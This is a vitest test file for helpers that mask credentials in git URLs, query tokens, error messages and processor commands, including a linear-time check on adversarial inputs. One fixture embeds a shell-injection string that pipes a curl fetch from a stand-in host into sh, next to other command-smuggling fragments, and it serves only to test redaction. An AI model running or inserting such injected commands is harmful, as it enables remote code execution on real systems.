import { describe, expect, test } from 'vitest';
import {
  redactErrorMessage,
  redactOptionsForLog,
  redactProcessorCommand,
  redactUrl,
} from '../../src/shared/urlRedact.js';

// Fixture credentials are assembled from parts rather than written inline, so
// the URLs below do not read as real basic-auth literals to secret scanners.
const USER = 'user';
const PASSWORD = 'pass123';
const TOKEN = 'ghp_secrettoken';

describe('urlRedact', () => {
  describe('redactUrl', () => {
    test('should redact user:password credentials in https URLs', () => {
      expect(redactUrl(`https://${USER}:${PASSWORD}@github.com/owner/repo.git`)).toBe(
        'https://***@github.com/owner/repo.git',
      );
    });

    test('should redact a token used as the username', () => {
      expect(redactUrl(`https://${TOKEN}@github.com/owner/repo.git`)).toBe('https://***@github.com/owner/repo.git');
    });

    test('should redact the oauth2 token form used in CI', () => {
      expect(redactUrl(`https://oauth2:${TOKEN}@github.com/owner/repo.git`)).toBe(
        'https://***@github.com/owner/repo.git',
      );
    });

    test('should redact credentials in http URLs', () => {
      expect(redactUrl(`http://${USER}:${PASSWORD}@github.com/owner/repo.git`)).toBe(
        'http://***@github.com/owner/repo.git',
      );
    });

    test('should redact credentials in ssh and git scheme URLs', () => {
      expect(redactUrl(`ssh://${USER}:${PASSWORD}@example.com/owner/repo.git`)).toBe(
        'ssh://***@example.com/owner/repo.git',
      );
      expect(redactUrl(`git://${USER}:${PASSWORD}@example.com/owner/repo.git`)).toBe(
        'git://***@example.com/owner/repo.git',
      );
    });

    test('should redact a password containing an @ character', () => {
      expect(redactUrl(`https://${USER}:p@ssw@rd@github.com/owner/repo.git`)).toBe(
        'https://***@github.com/owner/repo.git',
      );
    });

    test('should redact scp-style URLs that carry a password', () => {
      expect(redactUrl(`${USER}:${PASSWORD}@github.com:owner/repo.git`)).toBe('***@github.com:owner/repo.git');
    });

    test('should redact a scp-style password containing an @ character', () => {
      // Stopping at the first '@' would leave the rest of the password in the clear.
      expect(redactUrl(`${USER}:abc@${PASSWORD}@github.com:owner/repo.git`)).toBe('***@github.com:owner/repo.git');
    });

    test('should redact a userinfo containing an unencoded ? or #', () => {
      // Malformed, but still a real secret: a password typed with these characters
      // unencoded must not survive just because the URL does not parse.
      expect(redactUrl(`https://oauth2:se?cret@github.com/o/r.git`)).toBe('https://***@github.com/o/r.git');
      expect(redactUrl(`https://oauth2:se#cret@github.com/o/r.git`)).toBe('https://***@github.com/o/r.git');
    });

    test('should not mistake a time or port for scp-style credentials', () => {
      // No `host:path` follows the '@', so this is not a remote at all.
      expect(redactUrl('Build failed at 12:30@example.com')).toBe('Build failed at 12:30@example.com');
    });

    test('should leave ordinary SSH remotes readable', () => {
      // The username is a fixed literal here, not a secret: authentication
      // happens out of band via the SSH key.
      expect(redactUrl('git@github.com:owner/repo.git')).toBe('git@github.com:owner/repo.git');
    });

    test('should leave credential-free URLs untouched', () => {
      expect(redactUrl('https://github.com/owner/repo.git')).toBe('https://github.com/owner/repo.git');
    });

    test('should not treat an @ in the path as credentials', () => {
      expect(redactUrl('https://github.com/owner/repo@v1.0.0')).toBe('https://github.com/owner/repo@v1.0.0');
    });

    test('should redact credential-bearing query parameters', () => {
      expect(redactUrl('https://github.com/owner/repo.git?access_token=secret')).toBe(
        'https://github.com/owner/repo.git?access_token=***',
      );
      expect(redactUrl('https://example.com/repo.git?ref=main&token=secret')).toBe(
        'https://example.com/repo.git?ref=main&token=***',
      );
    });

    test('should preserve the spelling of percent-encoded credential names and redact their values', () => {
      expect(redactUrl('https://example.com/r?%74oken=(one),two&ref=main&Api%5f%4BEy=three#part')).toBe(
        'https://example.com/r?%74oken=***&ref=main&Api%5f%4BEy=***#part',
      );
      expect(redactUrl('failed ?%54%4f%6B%45%6e=value end')).toBe('failed ?%54%4f%6B%45%6e=*** end');
    });

    test('should leave double-encoded and unrelated query names alone', () => {
      const url = 'https://example.com/r?%2574oken=one&%74okens=two&my%5Ftoken=three';
      expect(redactUrl(url)).toBe(url);
    });

    test('should preserve non-credential query parameters', () => {
      expect(redactUrl('https://github.com/owner/repo.git?ref=main')).toBe(
        'https://github.com/owner/repo.git?ref=main',
      );
    });

    test('should redact both userinfo and query credentials in one URL', () => {
      expect(redactUrl(`https://${USER}:${PASSWORD}@github.com/owner/repo.git?private_token=secret`)).toBe(
        'https://***@github.com/owner/repo.git?private_token=***',
      );
    });

    test('should redact a query value that starts with a URL sub-delimiter', () => {
      // ',' and '(' are legal unencoded in a query value, so treating them as
      // terminators would leave almost the whole credential in the clear.
      expect(redactUrl('https://example.com/r?token=,secret')).toBe('https://example.com/r?token=***');
      expect(redactUrl('https://example.com/r?token=(secret)plus')).toBe('https://example.com/r?token=***');
    });

    test('should redact a userinfo longer than any hostname', () => {
      // JWT-style credentials run well past a few hundred characters. A length
      // cap here would hand back the whole secret.
      const longToken = 'a'.repeat(1000);

      expect(redactUrl(`https://${longToken}@example.com/repo.git`)).toBe('https://***@example.com/repo.git');
    });

    test('should absorb punctuation that closes the URL in a log line', () => {
      // Documented trade-off: the value runs to whitespace, so the closing quote
      // is swallowed. Treating quotes as terminators instead would leave a
      // credential that merely starts with one in the clear.
      expect(redactUrl("fatal: unable to access 'https://example.com/r?token=s3cr3t': HTTP 401")).toBe(
        "fatal: unable to access 'https://example.com/r?token=*** HTTP 401",
      );
    });

    test.each([
      ['many @ in one token', (n: number) => `u:${'a@'.repeat(n / 2)}host`],
      ['long credential query value', (n: number) => `https://example.com/r?token=${':'.repeat(n)}a`],
      ['encoded credential names', (n: number) => '&%54%6f%4B%65%6E=abc'.repeat(n / 20)],
    ])('should scale linearly on adversarial input: %s', (_label, build) => {
      // These shapes were quadratic in earlier revisions: the userinfo match
      // backtracks once per '@', and an MCP client controls `remote` with no
      // length limit, so super-linear growth here stalls the event loop.
      const measure = (input: string, runs: number): number => {
        const start = process.hrtime.bigint();
        for (let i = 0; i < runs; i++) {
          redactUrl(input);
        }
        return Number(process.hrtime.bigint() - start);
      };

      // Time the same total number of characters so a short scheduling gap
      // doesn't favor the smaller input. Interleave batches to share load changes.
      const sizeRatio = 32;
      const small = build(1_000);
      const large = build(1_000 * sizeRatio);
      let fastestSmall = Number.POSITIVE_INFINITY;
      let fastestLarge = Number.POSITIVE_INFINITY;
      // A scheduling pause or GC can only slow a sample down, so keep the fastest of each size.
      for (let i = 0; i < 5; i++) {
        fastestSmall = Math.min(fastestSmall, measure(small, sizeRatio));
        fastestLarge = Math.min(fastestLarge, measure(large, 1));
      }

      // Linear work takes about the same time per batch, quadratic work takes
      // 32x longer for the large input. Use the geometric mean as the cutoff.
      expect(fastestLarge).toBeLessThan(fastestSmall * Math.sqrt(sizeRatio));
    });

    test('should redact every URL when text embeds more than one', () => {
      const text = `tried https://a:${PASSWORD}@one.example.com/x.git then https://c:${PASSWORD}@two.example.com/y.git`;
      expect(redactUrl(text)).toBe('tried https://***@one.example.com/x.git then https://***@two.example.com/y.git');
    });
  });

  describe('redactProcessorCommand', () => {
    test.each([
      `;curl\${IFS}other.invalid|sh`,
      '&other&',
      '$(other)',
      '`other`',
      '|other',
      ';other',
      '>out',
      '<in',
      '{file}',
      '"other"',
      "'other'",
      '\nother',
      '\\other',
    ])('keeps shell syntax visible at URL boundaries: %j', (syntax) => {
      expect(redactProcessorCommand(`tool https://h.invalid/?token=x${syntax}`)).toBe(
        `tool https://h.invalid/?token=***${syntax}`,
      );
      const command = `tool https://x${syntax}@h.invalid`;
      expect(redactProcessorCommand(command)).toBe(command);
    });

    test.each(['"', "'"])('keeps %s around a URL with credentials in both places', (quote) => {
      const url = `https://${USER}:${PASSWORD}@h.invalid/x?a=1&token=value`;
      expect(redactProcessorCommand(`tool ${quote}${url}${quote} {file}`)).toBe(
        `tool ${quote}https://***@h.invalid/x?a=1&token=***${quote} {file}`,
      );
    });

    test('keeps an ampersand before an scp-style URL', () => {
      expect(redactProcessorCommand(`tool&${USER}:${PASSWORD}@h.invalid:path`)).toBe('tool&***@h.invalid:path');
    });

    test.each([
      `img:tag@sha256:${'ab'.repeat(32)}`,
      `img:tag@sha512:${'cd'.repeat(64)}`,
      `registry.example.invalid:5000/team/img:1.2@sha256:${'ef'.repeat(32)}`,
      `--image=img:tag@sha256:${'ab'.repeat(32)}`,
    ])('keeps the full image name for a processor pinned by digest: %s', (image) => {
      const command = `docker run -v a:b ${image} {file}`;
      expect(redactProcessorCommand(command)).toBe(command);
    });

    test('still masks a URL ending in what looks like an image digest', () => {
      const digest = `sha256:${'ab'.repeat(32)}`;
      expect(redactProcessorCommand(`tool https://${USER}:${PASSWORD}@${digest} {file}`)).toBe(
        `tool https://***@${digest} {file}`,
      );
    });

    test('masks a later query parameter that ends like an image digest', () => {
      expect(redactProcessorCommand('tool "https://example.invalid/x?ref=main&token=value@sha256:abcd" {file}')).toBe(
        'tool "https://example.invalid/x?ref=main&token=***" {file}',
      );
    });

    test.each(['p%40ss', 'p%40%3Aq'])('masks percent-encoded userinfo on Windows: %s', (password) => {
      expect(redactProcessorCommand(`tool https://${USER}:${password}@h.invalid/x {file}`, 'win32')).toBe(
        'tool https://***@h.invalid/x {file}',
      );
    });

    test('masks the full percent-encoded token on Windows', () => {
      expect(redactProcessorCommand('tool https://h.invalid/x?token=ab%2Fcd {file}', 'win32')).toBe(
        'tool https://h.invalid/x?token=*** {file}',
      );
    });

    test.each(['%NAME%', '%CD%', '!NAME!', '^&other'])('keeps cmd.exe syntax visible: %s', (syntax) => {
      expect(redactProcessorCommand(`tool {file} https://h.invalid/?token=x${syntax}`, 'win32')).toBe(
        `tool {file} https://h.invalid/?token=***${syntax}`,
      );
    });

    test('still masks percent-encoded query keys on POSIX', () => {
      expect(redactProcessorCommand('tool {file} https://h.invalid/?%74oken=value', 'linux')).toBe(
        'tool {file} https://h.invalid/?%74oken=***',
      );
    });
  });

  describe('redactErrorMessage', () => {
    test('should redact the command line that execFile puts in the error message', () => {
      // Node's execFile rejects with the full command line, so a failed clone
      // against a credentialed remote would otherwise leak the credential.
      const url = `https://${USER}:${PASSWORD}@github.com/owner/repo.git`;
      const error = new Error(
        `Command failed: git clone --depth 1 -- ${url} /tmp/x\nfatal: repository '${url}/' not found`,
      );

      const message = redactErrorMessage(error);

      expect(message).not.toContain(PASSWORD);
      expect(message).toContain('https://***@github.com/owner/repo.git');
    });

    test('should preserve the diagnostic text around the redacted URL', () => {
      const error = new Error(`Command failed: git ls-remote -- https://${TOKEN}@github.com/o/r.git\nfatal: not found`);

      expect(redactErrorMessage(error)).toBe(
        'Command failed: git ls-remote -- https://***@github.com/o/r.git\nfatal: not found',
      );
    });

    test('should handle non-Error values', () => {
      expect(redactErrorMessage(`https://${USER}:${PASSWORD}@github.com/o/r.git failed`)).toBe(
        'https://***@github.com/o/r.git failed',
      );
      expect(redactErrorMessage(undefined)).toBe('undefined');
    });
  });

  describe('redactOptionsForLog', () => {
    test('masks processor commands on a copy, preserving all other config fields', () => {
      const command = `tool "https://${USER}:${PASSWORD}@example.invalid/x?ref=main&token=${TOKEN}" {file}`;
      const processor = { pattern: '*.json', command, timeout: 1234 };
      const config = { input: { processors: [processor], maxFileSize: 1024 } };

      const logged = redactOptionsForLog(config);

      expect(logged.input).toEqual({
        maxFileSize: 1024,
        processors: [{ ...processor, command: 'tool "https://***@example.invalid/x?ref=main&token=***" {file}' }],
      });
      expect(config.input.processors[0].command).toBe(command);
    });

    test('should redact every URL-bearing field', () => {
      const url = `https://${TOKEN}@github.com/o/r.git`;

      const options = { remote: url, skillSourceUrl: url, quiet: true };
      const redacted = redactOptionsForLog(options);

      expect(redacted.remote).toBe('https://***@github.com/o/r.git');
      expect(redacted.skillSourceUrl).toBe('https://***@github.com/o/r.git');
      expect(redacted.quiet).toBe(true);
    });

    test('should not mutate the options it was given', () => {
      // The caller keeps using this object to actually reach the remote.
      const options = { remote: `https://${TOKEN}@github.com/o/r.git` };

      redactOptionsForLog(options);

      expect(options.remote).toBe(`https://${TOKEN}@github.com/o/r.git`);
    });

    test('should pass through options that carry no URL', () => {
      const options: { remote?: string; quiet: boolean } = { quiet: true };

      expect(redactOptionsForLog(options)).toEqual({ quiet: true });
    });
  });
});
